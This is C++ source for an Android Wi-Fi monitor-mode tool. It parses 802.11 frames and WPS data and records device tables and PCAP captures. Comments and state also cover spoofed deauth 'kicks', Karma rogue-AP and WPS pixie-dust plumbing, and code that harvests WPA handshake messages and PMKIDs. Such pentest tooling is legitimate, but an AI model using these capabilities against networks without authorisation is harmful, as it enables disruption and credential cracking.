// SPIKE: receive-only monitor-mode probe for RTL8812AU-family USB sticks.
//
// Kotlin opens the stick through Android's UsbManager (no root) and passes
// the file descriptor here; libusb wraps it and devourer brings the chip up
// in monitor mode. We never transmit. Besides counters, a per-device table
// (transmitter MAC, role, network names, WPS identity, traffic volume) is
// kept in memory for the on-phone device list; Kotlin decides what, if
// anything, leaves the phone. Each step is appended to the app's diagnostic trace *before* it is
// attempted, so a native crash still shows how far bring-up got.

#include <jni.h>
#include <android/log.h>
#include <libusb.h>

#include <algorithm>
#include <atomic>
#include <chrono>
#include <deque>
#include <cstdio>
#include <ctime>
#include <exception>
#include <memory>
#include <mutex>
#include <map>
#include <set>
#include <string>
#include <thread>
#include <time.h>
#include <vector>

#include "IRadio.h"
#include "jaguar1/RtlJaguarDevice.h"
#include "RxPacket.h"
#include "KarmaDrain.h"
#include "MonitorRssi.h"
#include "SelectedChannel.h"
#include "UsbOpen.h"
#include "WiFiDriver.h"
#include "logger.h"
#include "RadiotapBuilder.h"
#include "TxMode.h"
#include "KickFrames.h"
#include "EapolKey.h"
#include "sta/Dot11.h"

namespace {

constexpr const char *TAG = "whyfiusb";

// Stats slots shared with Kotlin (UsbMonitorNative.Stat) — keep in sync.
enum Stat {
    TOTAL, MGMT, CTRL, DATA, BEACON, PROBE_REQ, PROBE_RESP,
    PROBE_REQ_SOURCES, PROBE_REQ_LOCAL_ADMIN, PROBE_REQ_DIRECTED,
    CLIENTS_TO_AP, RSSI_MIN, RSSI_MAX, CURRENT_CHANNEL, STAGE, BAD_FCS_OR_SHORT,
    BEACON_CH_MATCH, BEACON_CH_OTHER, DEVICES, NO_RSSI, PCAP_BYTES, PCAP_TRUNCATED,
    EAPOL_KEY_FRAMES, BFI_VHT_FRAMES, BFI_HE_FRAMES, BFI_LINKS,
    HUNT_FRAMES, HUNT_WITH_RSSI,
    DEAUTH, DISASSOC, DEAUTH_BROADCAST, KICK_FRAMES, CSA,
    STAT_COUNT
};

std::atomic<long long> g_stats[STAT_COUNT];
std::atomic<bool> g_stop{false};
std::atomic<bool> g_running{false};
std::mutex g_sets_mu;
std::set<std::string> g_probe_sources, g_clients, g_bfi_links;
std::vector<long long> g_per_channel(256);
std::string g_trace_path;
// Hunt: one transmitter whose every frame's signal is buffered for the Hunt
// screen (several readings a second instead of the device table's last
// value), and an optional channel to stay on instead of hopping. Survives
// resetStats() so a Hunt armed before Start applies once the capture runs.
std::atomic<unsigned long long> g_hunt_key{0};  // 0 = no hunt
std::atomic<int> g_hunt_channel{0};             // 0 = keep hopping
// The hunted AP's own channel, from its beacons (DS Parameter / HT
// Operation). The channel a frame was heard on can be a neighbour on
// 2.4 GHz (a 1 Mbps frame is heard several channels away), so a lock
// prefers this one. 0 = not known.
std::atomic<int> g_hunt_beacon_channel{0};
// Per-antenna readings for a directional + omni antenna pair (Hunt "aim").
// OFDM frames report each RX path; CCK frames (the 1 Mbps beacons on
// 2.4 GHz) report only one combined value, so on 2.4 GHz the hop thread
// receives on one antenna at a time (RX path mask, Jaguar1 0x808: 0x11 = A,
// 0x22 = B), switching every HUNT_PATH_DWELL_MS, and each reading counts for
// the antenna that was on.
std::atomic<bool> g_hunt_split{false};
std::atomic<int> g_hunt_path{-1};             // -1 = all paths (normal); 0 = A only; 1 = B only
std::atomic<long long> g_hunt_path_at{0};     // bootMs of the last switch
std::atomic<int> g_rx_chains{-1};             // RX chains of the running adapter (-1 = none running)
std::atomic<bool> g_path_switchable{false};   // Jaguar1 with 2+ chains: aim can alternate paths on 2.4 GHz
constexpr long long HUNT_PATH_DWELL_MS = 300;
// Frames already in the USB pipeline at a switch were received on the
// previous antenna: not attributed for this long.
constexpr long long HUNT_PATH_SETTLE_MS = 40;
std::mutex g_hunt_mu;
std::vector<long long> g_hunt_buf;  // flat [bootMs, rssi, chainA, chainB, channel]
constexpr size_t HUNT_BUF_MAX = 5 * 2000;
std::mutex g_pcap_mu;
FILE *g_pcap = nullptr;
long long g_pcap_bytes = 0;
constexpr long long MAX_PCAP_BYTES = 200LL * 1024 * 1024;
// Threats (Net ops "⚠ Threats near us", docs/net-ops-threats.md): one TSV
// line per deauth/disassoc/CSA frame, drained each poll by threatEvents()
// and folded in Kotlin (MonitorThreats). Receive-only: we count what others
// send, we never send any ourselves.
std::mutex g_threat_mu;
std::deque<std::string> g_threat_buf;
constexpr size_t THREAT_BUF_MAX = 1000;
// ⚡ Armed kick (active net ops, docs/net-ops-threats.md): spoofed
// deauth/disassoc "from" an AP to one client or its whole BSS, built with
// devourer's station core and sent through the same claimed handle the RX
// loop runs on (the InitWrite + StartRxLoop pattern sta_client proves on
// air). Authorized engagements only — DISCLAIMER.md.
std::atomic<bool> g_tx_armed{false};
IRadio *g_radio = nullptr;  // set while a capture runs; kick() refuses before that
std::mutex g_kick_mu;
uint16_t g_kick_seq = 0;
std::vector<uint8_t> g_rt_24, g_rt_5;  // NOACK radiotap: 1M CCK / 6M OFDM
// ⚡ Continuous kick (docs/net-ops-threats.md): kickStart spawns a thread
// (kickLoop below) that sends a deauth burst and/or a CSA beacon train every
// 250 ms until kickStop()/a restart, or the capture ends — runProbe's
// teardown joins it before the radio dies, the same lifetime handshake as
// the one-shot kick. g_kick_channel is the hop loop's hold: the target
// AP's announced channel while a kick runs, 0 = none (keep hopping).
// g_kick_loop_frames is the loop's own frame count (besides KICK_FRAMES):
// only kickStop() zeroes it — the teardown just traces it — so a stop
// requested after the capture ended still returns the true total.
std::atomic<int> g_kick_channel{0};
std::atomic<bool> g_kick_active{false};
std::atomic<int> g_kick_loop_frames{0};
std::thread g_kick_thread;
// Frames of the kick a new kickStart replaced (read once by the service's
// kickReplaced after a successful start): the loop's counter above is
// restarted from zero at the same moment, so this is the only surviving
// copy for the replaced kick's kick_stop event. 0 = nothing was replaced.
std::atomic<int> g_kick_replaced_frames{0};
// Serializes spawn/join of g_kick_thread between kickStart, kickStop and
// the capture teardown: concurrent calls would otherwise race on the
// std::thread object itself. The loop thread never takes this mutex, and
// g_kick_mu is never held across a join — the loop thread may be waiting
// for g_kick_mu mid-tick, and joining it while holding it would deadlock.
std::mutex g_kick_thread_mu;

void put32(FILE *f, uint32_t v) { std::fwrite(&v, sizeof v, 1, f); }

void closePcap() {
    std::lock_guard<std::mutex> lock(g_pcap_mu);
    if (g_pcap) std::fclose(g_pcap);
    g_pcap = nullptr;
}

bool openPcap(const std::string &path) {
    if (path.empty()) return true;
    std::lock_guard<std::mutex> lock(g_pcap_mu);
    FILE *existing = std::fopen(path.c_str(), "rb");
    const bool append = existing != nullptr;
    long long previous_bytes = 0;
    if (existing) {
        unsigned char header[24] = {};
        bool valid = std::fread(header, 1, sizeof header, existing) == sizeof header &&
            header[0] == 0xd4 && header[1] == 0xc3 && header[2] == 0xb2 && header[3] == 0xa1 &&
            header[20] == 105 && header[21] == 0 && header[22] == 0 && header[23] == 0;
        if (std::fseek(existing, 0, SEEK_END) == 0) previous_bytes = std::ftell(existing);
        std::fclose(existing);
        if (!valid || previous_bytes < 24) return false;
        if (previous_bytes >= MAX_PCAP_BYTES) {
            g_pcap_bytes = previous_bytes;
            g_stats[PCAP_BYTES] = g_pcap_bytes;
            g_stats[PCAP_TRUNCATED] = 1;
            return true;
        }
    }
    g_pcap = std::fopen(path.c_str(), append ? "ab" : "wb");
    if (!g_pcap) return false;
    if (append) {
        g_pcap_bytes = previous_bytes;
        g_stats[PCAP_BYTES] = g_pcap_bytes;
        return true;
    }
    // Classic little-endian PCAP, DLT_IEEE802_11. The adapter supplies a full
    // 802.11 frame including FCS; no radiotap metadata is invented here.
    put32(g_pcap, 0xa1b2c3d4); uint16_t v = 2; std::fwrite(&v, 2, 1, g_pcap); v = 4; std::fwrite(&v, 2, 1, g_pcap);
    put32(g_pcap, 0); put32(g_pcap, 0); put32(g_pcap, 65535); put32(g_pcap, 105);
    g_pcap_bytes = 24;
    g_stats[PCAP_BYTES] = g_pcap_bytes;
    return true;
}

void writePcap(const Packet &packet) {
    std::lock_guard<std::mutex> lock(g_pcap_mu);
    if (!g_pcap || g_pcap_bytes + 16 + static_cast<long long>(packet.Data.size()) > MAX_PCAP_BYTES) {
        if (g_pcap) { g_stats[PCAP_TRUNCATED] = 1; std::fclose(g_pcap); g_pcap = nullptr; }
        return;
    }
    const auto now = std::chrono::system_clock::now().time_since_epoch();
    const auto us = std::chrono::duration_cast<std::chrono::microseconds>(now).count();
    put32(g_pcap, static_cast<uint32_t>(us / 1000000)); put32(g_pcap, static_cast<uint32_t>(us % 1000000));
    put32(g_pcap, static_cast<uint32_t>(packet.Data.size())); put32(g_pcap, static_cast<uint32_t>(packet.Data.size()));
    std::fwrite(packet.Data.data(), 1, packet.Data.size(), g_pcap);
    g_pcap_bytes += 16 + static_cast<long long>(packet.Data.size());
    g_stats[PCAP_BYTES] = g_pcap_bytes;
}

void trace(const std::string &msg) {
    __android_log_write(ANDROID_LOG_INFO, TAG, msg.c_str());
    if (g_trace_path.empty()) return;
    // Same line format as DiagnosticTrace.kt: "<ISO-UTC> <message>".
    // Open/append/close per line so the line is on disk before the next step.
    if (FILE *f = std::fopen(g_trace_path.c_str(), "a")) {
        char ts[32];
        std::time_t now = std::time(nullptr);
        std::strftime(ts, sizeof ts, "%Y-%m-%dT%H:%M:%SZ", std::gmtime(&now));
        std::fprintf(f, "%s usbmon: %s\n", ts, msg.c_str());
        std::fclose(f);
    }
}

std::string mac(const uint8_t *p) {
    char b[18];
    std::snprintf(b, sizeof b, "%02x:%02x:%02x:%02x:%02x:%02x", p[0], p[1], p[2], p[3], p[4], p[5]);
    return b;
}

// One transmitter (or a client seen as a data-frame receiver).
constexpr int ROLE_AP = 1, ROLE_CLIENT = 2;
constexpr size_t MAX_DEVICES = 4000, MAX_NAMES = 16;

struct Device {
    int roles = 0;
    long long frames = 0, probeReqs = 0, bytesUp = 0, bytesDown = 0;
    int bestRssi = -1000;  // -1000 = no reading
    int lastRssi = -1000;
    long long lastRssiBootMs = 0;
    int lastRssiChannel = 0;
    std::set<int> channels;
    // The AP's own channel claim (DS Parameter Set / HT Operation primary
    // from its beacons), unlike [channels]/[lastRssiChannel] which can bleed
    // onto adjacent channels at 1 Mbps. 0 = not announced.
    int annCh = 0;
    std::string ssid;                // beaconed network name (APs)
    std::set<std::string> probed;    // network names asked for (clients)
    bool wildcardProbe = false;
    std::set<std::string> bssids;    // APs this client exchanged data with
    std::string wpsName, wpsManufacturer, wpsModel, wpsModelNumber, wpsSerial;
    std::string wpsPrimaryType, wpsConfigMethods, wpsState, wpsLocked;
    std::string security, akms, pairwiseCiphers, groupCipher, pmf;
    long long firstMs = 0, lastMs = 0;
};

std::map<uint64_t, Device> g_devices;  // guarded by g_sets_mu

// WPA 4-way handshake evidence (whyfi "handshake harvest",
// docs/superpowers/specs/2026-12-30-handshake-harvest-design.md):
// per client MAC the AP MACs with a mask of the 4-way messages seen
// (bit 0 = M1 .. bit 3 = M4, EapolKey.h numbering) and any PMKID an M1
// carried. Group-key frames (no pairwise bit) never touch these.
std::map<std::string, std::map<std::string, uint8_t>> g_eapol_pairs;
std::map<std::string, std::map<std::string, std::string>> g_eapol_pmkids;

// 🪄 WPS exchange plumbing (pixie dust, plan Task 5): when armed, frames
// between our MAC and the target AP — association (auth/assoc subtypes)
// and EAPOL-EAP data — are hex-dumped to a bounded buffer Kotlin drains
// (wpsEvents()); wpsSend() injects our side via the kick TX path. The
// channel hold mirrors the kick's (g_wps_channel), consumed by the same
// hop loop. One active radio op: the service guarantees kick/harvest/wps
// are mutually exclusive.
std::mutex g_wps_mu;
std::string g_wps_ap, g_wps_our;  // colon MACs, guarded by g_wps_mu
std::atomic<int> g_wps_channel{0};
std::deque<std::string> g_wps_buf;
constexpr size_t WPS_BUF_MAX = 64;

bool wpsArmed() {
    std::lock_guard<std::mutex> l(g_wps_mu);
    return !g_wps_ap.empty();
}

// A frame the exchange cares about: one of our two MACs on each side.
bool wpsPair(const uint8_t *a, const uint8_t *b) {
    std::lock_guard<std::mutex> l(g_wps_mu);
    if (g_wps_ap.empty()) return false;
    return (mac(a) == g_wps_ap && mac(b) == g_wps_our) || (mac(a) == g_wps_our && mac(b) == g_wps_ap);
}

void pushWps(const char *type, const uint8_t *d, size_t n) {
    std::string hexd;
    hexd.reserve(n * 2);
    static const char *kHex = "0123456789abcdef";
    for (size_t i = 0; i < n; i++) {
        hexd += kHex[d[i] >> 4];
        hexd += kHex[d[i] & 0xf];
    }
    std::lock_guard<std::mutex> l(g_wps_mu);
    if (g_wps_buf.size() >= WPS_BUF_MAX) g_wps_buf.pop_front();
    g_wps_buf.push_back(std::string(type) + '\t' + hexd);
}

// 🧲 Karma rogue-AP plumbing (plan Task 3): when armed, we are the
// RESPONDER with a WILDCARD peer set — any client's directed probes, open
// auths, (re)assoc requests and EAPOL-to-us drain to Kotlin
// (karmaEvents()); karmaSend() injects and records our side (Task 4). The
// channel hold mirrors the kick/wps one, consumed by the same hop loop. The
// wps arm refuses while karma is armed and vice versa (one radio op).
// The arm gate (security review: the sibling-arm TOCTOU): wpsArm and
// karmaArm check the other's armed state and set their own under this one
// mutex, so two racing arms cannot both pass. The service already
// serializes them under its kickLock — this is the native belt-and-braces.
std::mutex g_arm_mu;
std::mutex g_karma_mu;
uint8_t g_karma_our_b[6] = {0, 0, 0, 0, 0, 0};
std::atomic<bool> g_karma_armed{false};
std::atomic<int> g_karma_channel{0};
std::deque<std::string> g_karma_buf;
constexpr size_t KARMA_BUF_MAX = 128;

bool karmaArmed() { return g_karma_armed.load(); }

void pushKarma(const char *type, const uint8_t *d, size_t n) {
    std::string hexd;
    hexd.reserve(n * 2);
    static const char *kHex = "0123456789abcdef";
    for (size_t i = 0; i < n; i++) {
        hexd += kHex[d[i] >> 4];
        hexd += kHex[d[i] & 0xf];
    }
    std::lock_guard<std::mutex> l(g_karma_mu);
    if (g_karma_buf.size() >= KARMA_BUF_MAX) g_karma_buf.pop_front();
    g_karma_buf.push_back(std::string(type) + '\t' + hexd);
}
long long g_start_ms = 0;

long long nowMs() {
    return std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::steady_clock::now().time_since_epoch()).count();
}

long long bootMs() {
    timespec ts{};
    clock_gettime(CLOCK_BOOTTIME, &ts);
    return static_cast<long long>(ts.tv_sec) * 1000 + ts.tv_nsec / 1000000;
}

uint64_t key(const uint8_t *p) {
    uint64_t k = 0;
    for (int i = 0; i < 6; i++) k = (k << 8) | p[i];
    return k;
}

std::string keyMac(uint64_t k) {
    uint8_t b[6];
    for (int i = 5; i >= 0; i--) { b[i] = k & 0xff; k >>= 8; }
    return mac(b);
}

bool isUnicast(const uint8_t *p) { return (p[0] & 0x01) == 0; }

// One threat TSV line: bootMs, kind, sender, target, reason, ch, rssi
// (MonitorThreats.parse — keep in sync).
void pushThreat(const char *kind, const uint8_t *sender, const uint8_t *target,
                int reason, int ch, int rssi) {
    std::lock_guard<std::mutex> tl(g_threat_mu);
    if (g_threat_buf.size() >= THREAT_BUF_MAX) g_threat_buf.pop_front();
    g_threat_buf.push_back(std::to_string(bootMs()) + '\t' + kind + '\t' + mac(sender) +
        '\t' + mac(target) + '\t' + std::to_string(reason) + '\t' +
        std::to_string(ch) + '\t' + std::to_string(rssi));
}

// Printable, single-line, separator-free text for the TSV export.
std::string clean(const uint8_t *p, size_t n) {
    std::string out;
    for (size_t i = 0; i < n && out.size() < 64; i++) {
        uint8_t c = p[i];
        out += (c >= 0x20 && c != 0x7f && c != '\t' && c != '|') ? static_cast<char>(c) : '?';
    }
    return out;
}

bool allZero(const uint8_t *p, size_t n) {
    for (size_t i = 0; i < n; i++) if (p[i]) return false;
    return true;
}

Device *device(uint64_t k, long long t) {  // caller holds g_sets_mu
    auto it = g_devices.find(k);
    if (it == g_devices.end()) {
        if (g_devices.size() >= MAX_DEVICES) return nullptr;
        it = g_devices.emplace(k, Device{}).first;
        it->second.firstMs = t;
        g_stats[DEVICES] = static_cast<long long>(g_devices.size());
    }
    it->second.lastMs = t;
    return &it->second;
}

using MonitorRssi::isCck;
using MonitorRssi::frameRssi;

// Hunt diagnostics since the last huntDiag() call: frame counts and the
// range each formula gives, to see which one follows the device.
struct HuntDiag {
    long long cck = 0, ofdm = 0;
    int minCck = 0, maxCck = -1000, minGain = 0, maxGain = -1000, minPwdb = 0, maxPwdb = -1000;
    int lastRate = -1, lastAgc = -1, lastGainA = -1, lastPwdb = -1;
    long long pathA = 0, pathB = 0, switches = 0;  // per-antenna readings (aim)
    int minA = 0, maxA = -1000, minB = 0, maxB = -1000;
};
HuntDiag g_hunt_diag;  // guarded by g_hunt_mu

// One path's signal in dBm, or -1000 without one (same scale as frameRssi).
int chainRssi(const rx_pkt_attrib &a, int i) {
    if (!a.physt || a.rssi[i] == 0 || isCck(a)) return -1000;
    const int dbm = (a.rssi[i] & 0x7F) - 110;
    return dbm >= -100 && dbm <= -5 ? dbm : -1000;
}

struct Ies {
    std::string ssid;
    bool hasSsid = false, wildcard = false;
    int channel = 0;  // DS Parameter Set (2.4 GHz) or HT Operation primary channel
    // Channel Switch Announcement (IE 37): body is [mode, new channel,
    // count]. csaCount < 0 = element not present; the AP tells its BSS to
    // move to csaChannel in csaCount beacons (0 = at once).
    int csaMode = 0, csaChannel = 0, csaCount = -1;
    std::string wpsName, wpsManufacturer, wpsModel, wpsModelNumber, wpsSerial;
    std::string wpsPrimaryType, wpsConfigMethods, wpsState, wpsLocked;
    std::string security, akms, pairwiseCiphers, groupCipher, pmf;
};

std::string hexValue(const uint8_t *p, size_t n) {
    std::string value;
    char b[3];
    for (size_t i = 0; i < n; i++) {
        std::snprintf(b, sizeof b, "%02x", p[i]);
        value += b;
    }
    return value;
}

std::string suite(const uint8_t *p, bool akm) {
    if (!((p[0] == 0x00 && p[1] == 0x0f && p[2] == 0xac) ||
          (p[0] == 0x00 && p[1] == 0x50 && p[2] == 0xf2))) return hexValue(p, 4);
    if (akm) {
        switch (p[3]) {
            case 1: return "802.1X"; case 2: return "PSK"; case 3: return "FT-802.1X";
            case 4: return "FT-PSK"; case 5: return "802.1X-SHA256"; case 6: return "PSK-SHA256";
            case 8: return "SAE"; case 9: return "FT-SAE"; case 11: return "Suite-B";
            case 12: return "Suite-B-192"; case 18: return "OWE";
            default: return hexValue(p, 4);
        }
    }
    switch (p[3]) {
        case 1: return "WEP40"; case 2: return "TKIP"; case 4: return "CCMP-128";
        case 5: return "WEP104"; case 8: return "GCMP-128"; case 9: return "GCMP-256";
        case 10: return "CCMP-256"; default: return hexValue(p, 4);
    }
}

void parseSecurity(const uint8_t *p, size_t n, Ies &out, const char *protocol) {
    if (n < 8 || p[0] != 1 || p[1] != 0) return;
    size_t i = 2;
    const std::string group = suite(p + i, false); i += 4;
    auto list = [&](bool akm, std::string &target) -> bool {
        if (i + 2 > n) return false;
        const size_t count = p[i] | (static_cast<size_t>(p[i + 1]) << 8); i += 2;
        if (count > (n - i) / 4) return false;
        for (size_t j = 0; j < count; j++, i += 4) {
            const auto name = suite(p + i, akm);
            if (target.find(name) == std::string::npos) {
                if (!target.empty()) target += "+";
                target += name;
            }
        }
        return true;
    };
    std::string pairwise, akms;
    if (!list(false, pairwise) || !list(true, akms)) return;
    if (!out.security.empty()) out.security += "+";
    out.security += protocol;
    out.groupCipher = group;
    out.pairwiseCiphers = pairwise;
    out.akms = akms;
    if (i + 2 <= n && protocol[0] == 'R') {
        const int caps = p[i] | (p[i + 1] << 8);
        out.pmf = (caps & 0x40) ? "required" : ((caps & 0x80) ? "capable" : "disabled");
    }
}

// WPS attributes (big-endian type/length) inside vendor IE 00:50:F2 type 4.
void parseWps(const uint8_t *p, size_t n, Ies &out) {
    size_t i = 0;
    while (i + 4 <= n) {
        const int type = (p[i] << 8) | p[i + 1], len = (p[i + 2] << 8) | p[i + 3];
        if (i + 4 + len > n) break;
        const uint8_t *v = p + i + 4;
        if (type == 0x1011) out.wpsName = clean(v, len);
        else if (type == 0x1021) out.wpsManufacturer = clean(v, len);
        else if (type == 0x1023) out.wpsModel = clean(v, len);
        else if (type == 0x1024) out.wpsModelNumber = clean(v, len);
        else if (type == 0x1042) out.wpsSerial = clean(v, len);
        else if (type == 0x1054 && len == 8) out.wpsPrimaryType =
            std::to_string((v[0] << 8) | v[1]) + ":" + hexValue(v + 2, 4) + ":" +
            std::to_string((v[6] << 8) | v[7]);
        else if (type == 0x1008 && len == 2) out.wpsConfigMethods = hexValue(v, 2);
        else if (type == 0x1044 && len == 1) out.wpsState = v[0] == 2 ? "configured" : (v[0] == 1 ? "unconfigured" : hexValue(v, 1));
        else if (type == 0x1057 && len == 1) out.wpsLocked = v[0] ? "yes" : "no";
        i += 4 + len;
    }
}

Ies parseIes(const uint8_t *p, size_t n) {
    Ies out;
    size_t i = 0;
    while (i + 2 <= n) {
        const int id = p[i], len = p[i + 1];
        if (i + 2 + len > n) break;
        const uint8_t *v = p + i + 2;
        if (id == 0 && !out.hasSsid) {
            out.hasSsid = true;
            out.wildcard = len == 0 || allZero(v, len);
            if (!out.wildcard) out.ssid = clean(v, len);
        } else if (id == 3 && len >= 1) {
            out.channel = v[0];
        } else if (id == 37 && len >= 3) {
            out.csaMode = v[0]; out.csaChannel = v[1]; out.csaCount = v[2];
        } else if (id == 61 && len >= 1 && out.channel == 0) {
            out.channel = v[0];
        } else if (id == 48) {
            parseSecurity(v, len, out, "RSN");
        } else if (id == 221 && len >= 4 && v[0] == 0x00 && v[1] == 0x50 && v[2] == 0xF2 && v[3] == 0x01) {
            parseSecurity(v + 4, len - 4, out, "WPA");
        } else if (id == 221 && len >= 4 && v[0] == 0x00 && v[1] == 0x50 && v[2] == 0xF2 && v[3] == 0x04) {
            parseWps(v + 4, len - 4, out);
        }
        i += 2 + len;
    }
    return out;
}

void applyWps(Device *dv, const Ies &ies) {
    if (!ies.wpsName.empty()) dv->wpsName = ies.wpsName;
    if (!ies.wpsManufacturer.empty()) dv->wpsManufacturer = ies.wpsManufacturer;
    if (!ies.wpsModel.empty()) dv->wpsModel = ies.wpsModel;
    if (!ies.wpsModelNumber.empty()) dv->wpsModelNumber = ies.wpsModelNumber;
    if (!ies.wpsSerial.empty()) dv->wpsSerial = ies.wpsSerial;
    if (!ies.wpsPrimaryType.empty()) dv->wpsPrimaryType = ies.wpsPrimaryType;
    if (!ies.wpsConfigMethods.empty()) dv->wpsConfigMethods = ies.wpsConfigMethods;
    if (!ies.wpsState.empty()) dv->wpsState = ies.wpsState;
    if (!ies.wpsLocked.empty()) dv->wpsLocked = ies.wpsLocked;
    if (!ies.security.empty()) {
        dv->security = ies.security;
        dv->akms = ies.akms;
        dv->pairwiseCiphers = ies.pairwiseCiphers;
        dv->groupCipher = ies.groupCipher;
        dv->pmf = ies.pmf;
    }
}

// Count cleartext EAPOL-Key data frames, including QoS and four-address data.
// This is evidence of key exchange traffic, not proof of a complete handshake.
bool isEapolKey(const uint8_t *d, size_t n) {
    if ((d[0] & 0x0c) != 0x08 || (d[1] & 0x40)) return false;
    const bool qos = (d[0] & 0x80) != 0;
    const size_t header = 24 + ((d[1] & 0x03) == 0x03 ? 6 : 0) +
        (qos ? 2 : 0) + (qos && (d[1] & 0x80) ? 4 : 0);
    if (n < header + 8 + 4) return false;
    const uint8_t *llc = d + header;
    const uint8_t eapolLlc[] = {0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e};
    if (!std::equal(eapolLlc, eapolLlc + 8, llc)) return false;
    const uint8_t *e = llc + 8;
    const size_t declared = (static_cast<size_t>(e[2]) << 8) | e[3];
    return e[1] == 3 && declared >= 95 && n >= header + 8 + 4 + declared;
}

// 🧲/⚡ Pairwise 4-way pair-mask update (karma plan Task 4): shared by the
// RX handler and karmaSend's recorded-TX path — our transmitted M1/M3 must
// classify exactly as if received (TX does not loop back over the air; the
// lykers kick bench: 456 sent, 0 attributable received).
void noteEapol(const uint8_t *d, size_t n) {
    const uint8_t fc1 = d[1];
    const EapolView ev = eapolOfFrame(d, n);
    const int msg = ev.msg ? eapolKeyMsg(ev.keyInfo) : 0;
    if (msg > 0 && (fc1 & 0x3) != 0x3) {
        const uint8_t *cl = (fc1 & 0x3) == 0x1 ? d + 10 : d + 4;
        const uint8_t *ap = (fc1 & 0x3) == 0x1 ? d + 4 : d + 10;
        const std::string clS = mac(cl), apS = mac(ap);
        g_eapol_pairs[clS][apS] |= static_cast<uint8_t>(1 << (msg - 1));
        if (msg == 1) {
            uint8_t pm[16];
            if (eapolPmkidFromM1(ev.msg, ev.len, pm)) {
                char hex[33];
                for (int i = 0; i < 16; i++) std::snprintf(hex + i * 2, 3, "%02x", pm[i]);
                g_eapol_pmkids[clS][apS] = hex;
            }
        }
    }
}

void onFrame(const Packet &packet, MonitorRssi::Format signalFormat) {
    const auto &a = packet.RxAtrib;
    if (a.crc_err || a.icv_err) { g_stats[BAD_FCS_OR_SHORT]++; return; }
    writePcap(packet);
    const auto &raw = packet.Data;
    // Data includes the 4-byte FCS; parse only the frame itself.
    if (raw.size() < 4 + 10) { g_stats[BAD_FCS_OR_SHORT]++; return; }
    const uint8_t *d = raw.data();
    const size_t n = raw.size() - 4;

    g_stats[TOTAL]++;
    const int ch = static_cast<int>(g_stats[CURRENT_CHANNEL].load());
    const int rssi = frameRssi(a, signalFormat);
    if (rssi == -1000) {
        g_stats[NO_RSSI]++;
    } else {
        if (rssi < g_stats[RSSI_MIN]) g_stats[RSSI_MIN] = rssi;
        if (rssi > g_stats[RSSI_MAX]) g_stats[RSSI_MAX] = rssi;
    }

    const uint8_t fc0 = d[0], fc1 = d[1];

    // 🧲 Karma drain (plan Task 3): the mgmt frames the wps path never
    // pushed (its Kotlin driver waits for auth/assoc events nothing
    // emits — the Magenta Pixie timeout) plus the client's EAPOL-to-us.
    if (g_karma_armed.load()) {
        const int kk = whyfi::karmaKind(d, n, g_karma_our_b);
        if (kk) pushKarma(kk == 1 ? "probe" : kk == 2 ? "auth" : kk == 3 ? "assoc" : "eapol", d, n);
    }
    const int type = (fc0 >> 2) & 0x3, subtype = (fc0 >> 4) & 0xF;

    // Hunt target sent this frame (addr2 = transmitter; among control frames
    // only BlockAckReq, BlockAck, PS-Poll and RTS carry one).
    const unsigned long long huntKey = g_hunt_key.load();
    const bool fromHunted = huntKey != 0 && n >= 16 &&
        (type != 1 || (subtype >= 8 && subtype <= 11)) && key(d + 10) == huntKey;
    if (fromHunted) {
        g_stats[HUNT_FRAMES]++;
        std::lock_guard<std::mutex> hl(g_hunt_mu);
        auto &dg = g_hunt_diag;
        auto range = [](int v, int &lo, int &hi) { if (v == -1000) return; if (hi == -1000 || v < lo) lo = v; if (v > hi) hi = v; };
        if (isCck(a)) { dg.cck++; range(rssi, dg.minCck, dg.maxCck); }
        else {
            dg.ofdm++; range(rssi, dg.minGain, dg.maxGain);
        }
        // Keep the diagnostic array shape; AGC/PWDB are no longer passed
        // through unrelated fields by the old local parser patch.
        dg.lastRate = a.data_rate; dg.lastAgc = -1; dg.lastGainA = a.rssi[0];
        dg.lastPwdb = -1;
    }
    if (fromHunted && rssi != -1000) {
        g_stats[HUNT_WITH_RSSI]++;
        std::lock_guard<std::mutex> hl(g_hunt_mu);
        if (g_hunt_buf.size() >= HUNT_BUF_MAX) g_hunt_buf.erase(g_hunt_buf.begin(), g_hunt_buf.begin() + 5);
        int chainA = chainRssi(a, 0), chainB = chainRssi(a, 1);
        const int path = g_hunt_path.load();
        if (path >= 0) {
            // One antenna at a time: the frame's own value belongs to it
            // (OFDM: that path's report, the other path is masked off).
            const long long now = bootMs();
            const int v = now - g_hunt_path_at.load() < HUNT_PATH_SETTLE_MS ? -1000
                        : isCck(a) ? rssi : chainRssi(a, path);
            chainA = path == 0 ? v : -1000;
            chainB = path == 1 ? v : -1000;
        }
        auto &dg = g_hunt_diag;
        auto range = [](int v, int &lo, int &hi) { if (hi == -1000 || v < lo) lo = v; if (v > hi) hi = v; };
        if (chainA != -1000) { dg.pathA++; range(chainA, dg.minA, dg.maxA); }
        if (chainB != -1000) { dg.pathB++; range(chainB, dg.minB, dg.maxB); }
        g_hunt_buf.insert(g_hunt_buf.end(), {bootMs(), rssi, chainA, chainB, ch});
    }
    const long long t = nowMs() - g_start_ms;

    std::lock_guard<std::mutex> lock(g_sets_mu);
    if (ch > 0 && ch < 256) g_per_channel[ch]++;
    if (type == 1) { g_stats[CTRL]++; return; }  // control frames carry no transmitter identity worth keeping
    if (n < 24) { g_stats[BAD_FCS_OR_SHORT]++; return; }
    const uint8_t *addr1 = d + 4, *addr2 = d + 10, *addr3 = d + 16;

    auto seen = [&](Device *dv) {
        if (!dv) return;
        dv->frames++;
        if (rssi > dv->bestRssi) dv->bestRssi = rssi;
        if (rssi != -1000) {
            dv->lastRssi = rssi;
            dv->lastRssiBootMs = bootMs();
            dv->lastRssiChannel = ch;
        }
        if (ch > 0) dv->channels.insert(ch);
    };

    if (type == 0) {
        g_stats[MGMT]++;
        if (subtype == 8 || subtype == 5) {  // beacon / probe response: addr2 is the AP
            if (subtype == 8) g_stats[BEACON]++; else g_stats[PROBE_RESP]++;
            if (n < 36) return;
            const Ies ies = parseIes(d + 36, n - 36);
            if (subtype == 8 && ies.channel > 0)
                g_stats[ies.channel == ch ? BEACON_CH_MATCH : BEACON_CH_OTHER]++;
            // Hunt: the AP says where it really is; a lock moves there.
            if (fromHunted && ies.channel > 0 && ies.channel < 256) {
                g_hunt_beacon_channel = ies.channel;
                if (g_hunt_channel.load() > 0 && g_hunt_channel.load() != ies.channel) g_hunt_channel = ies.channel;
            }
            Device *dv = device(key(addr2), t);
            seen(dv);
            if (dv) {
                dv->roles |= ROLE_AP;
                if (ies.channel > 0) dv->annCh = ies.channel;
